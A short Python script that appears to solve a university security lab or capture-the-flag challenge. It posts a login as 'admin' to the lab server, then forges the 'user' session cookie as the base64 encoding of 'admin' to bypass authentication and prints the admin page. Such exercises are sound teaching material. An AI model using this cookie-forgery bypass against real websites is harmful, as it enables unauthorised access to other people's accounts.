import requests

SERVER = "http://mustard.stt.rnl.tecnico.ulisboa.pt:25056"

session = requests.Session()

r = session.get(SERVER)

payload = {
    "username": "admin"
}

r = session.post(SERVER, data=payload)

session.cookies.set(
    "user",
    "YWRtaW4=",
    domain="mustard.stt.rnl.tecnico.ulisboa.pt",
    path="/"
)

r = session.get(SERVER)
print(r.text)
